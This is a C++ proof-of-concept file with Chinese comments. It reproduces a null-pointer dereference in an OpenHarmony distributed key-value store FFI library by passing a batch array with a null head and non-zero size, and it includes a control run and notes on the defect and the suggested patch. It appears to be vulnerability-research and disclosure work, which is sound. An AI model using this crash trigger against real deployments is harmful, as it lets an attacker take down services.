/*
 * kv_ffi_array_validation 真库级运行 PoC — libcj_distributed_kv_store_ffi.z.so
 * CArrEntry.head 空指针解引用（CWE-476）
 *
 * 缺陷（同 case.json candidate）：
 *   distributed_kv_store_impl.cpp CArrayEntryToEntries（L373-383）：
 *     for (i < cArrEntry.size) Entry e = CEntryToEntry(cArrEntry.head[i]);
 *     head 从未判空 —— {head=NULL, size>0} 首轮取下标即空指针解引用。
 *   CArrStrToVectorKey（L423-431）同族（DeleteBatch 路径）。
 *
 * 上游修复：无（本案 patch.diff 为建议补丁——head 判空 + 空集返回）。
 *
 * 真库构建（2026-12-21）：
 *   ~/oh 工作树，从官方 out/x86_64_virt 构建图的 ninja 子文件提取 FFI
 *   三源文件的官方编译 flags（defines/include_dirs/cflags/cflags_cc 逐字
 *   复制），手动编译 ffi.cpp/impl.cpp/utils.cpp 并链接为
 *   libcj_distributed_kv_store_ffi.z.so（依赖 20 个官方构建产物 so +
 *   musl sysroot + OH clang runtime——全部官方产物，零 FFI 源码改动，
 *   与 bt 案真库构建口径一致）。
 *
 * 触发链（同 CJ 应用真实调用路径）：
 *   FfiOHOSDistributedKVStoreSingleKVStorePutBatch(id, {head=NULL, size=1})
 *     → FFIData::GetData<CJSingleKVStore>(id)      （C++ 侧预注册实例）
 *     → CJSingleKVStore::PutBatch(cArrEntry)
 *     → CArrayEntryToEntries(cArrEntry)            ← 实参求值阶段
 *     → cArrEntry.head[0]                          ← SIGSEGV（FFI 库内）
 *
 * Context 限制的绕法：CreateKVManager 需要 AbilityRuntime::Context*（纯 C
 * 不可构造，case.json 记录的隔离限制）。本 PoC 直接用
 * FFIData::Create<CJSingleKVStore> 注册实例——这正是 CJ 侧绑定创建实例的
 * 同一机制（构造函数仅存 storeId，kvStore_ 默认空）。
 *
 * 判读（gdb 归因，bt 案配方）：
 *   trigger：SIGSEGV，帧 = CArrayEntryToEntries（FFI 库 .text 内，
 *     impl.cpp L379 head[i]）→ 缺陷点被真库级定点命中。
 *   control：合法 head（单个 string entry，tag=STRING=0），转换函数
 *     完整执行成功（head[i] 在界、key/value 均合法）；随后
 *     CJSingleKVStore::PutBatch 在空 kvStore_ 上解引用——这是本 harness
 *     的环境限制帧（无分布式服务，非缺陷），帧归属不同函数即证明差异
 *     仅来自 head 判空缺失。
 *
 * 用法：./poc_kv_ffi trigger|control（见 runner.sh：隔离进程 + gdb 归因）
 */
#include <cstdint>
#include <cstdio>
#include <cstring>
#include <string>

#include "distributed_kv_store_impl.h"

extern "C" int32_t FfiOHOSDistributedKVStoreSingleKVStorePutBatch(
    int64_t id, const OHOS::DistributedKVStore::CArrEntry cArrEntry);

int main(int argc, char **argv)
{
    if (argc != 2 || (strcmp(argv[1], "trigger") && strcmp(argv[1], "control"))) {
        fprintf(stderr, "usage: %s trigger|control\n", argv[0]);
        return 2;
    }
    int control = !strcmp(argv[1], "control");

    /* CJ 侧绑定创建实例的同一机制注册 CJSingleKVStore */
    auto instance = OHOS::FFI::FFIData::Create<OHOS::DistributedKVStore::CJSingleKVStore>(
        std::string("poc_store"));
    if (instance == nullptr) {
        fprintf(stderr, "FFIData::Create failed\n");
        return 3;
    }
    int64_t id = instance->GetID();
    printf("case=kv_ffi_%s instance_id=%lld\n", argv[1], (long long)id);

    if (control) {
        /* 合法 CEntry：key 合法、value=string（tag=STRING=0）均合法分配 */
        static char keyBuf[] = "poc_key";
        static char valBuf[] = "poc_value";
        OHOS::DistributedKVStore::ValueType vt;
        memset(&vt, 0, sizeof(vt));
        vt.string = valBuf;
        vt.tag = 0; /* STRING */
        OHOS::DistributedKVStore::CEntry entries[1];
        entries[0].key = keyBuf;
        entries[0].value = vt;
        OHOS::DistributedKVStore::CArrEntry arr;
        arr.head = entries;
        arr.size = 1;
        printf("case=kv_ffi_control dispatching put_batch (legal head, size=1)\n");
        int32_t ret = FfiOHOSDistributedKVStoreSingleKVStorePutBatch(id, arr);
        printf("case=kv_ffi_control returned ret=%d\n", ret);
    } else {
        /* 缺陷输入：head=NULL, size=1 */
        OHOS::DistributedKVStore::CArrEntry arr;
        arr.head = nullptr;
        arr.size = 1;
        printf("case=kv_ffi_trigger dispatching put_batch (head=NULL, size=1)\n");
        int32_t ret = FfiOHOSDistributedKVStoreSingleKVStorePutBatch(id, arr);
        printf("case=kv_ffi_trigger returned ret=%d (unexpected: no crash)\n", ret);
    }
    return 0;
}
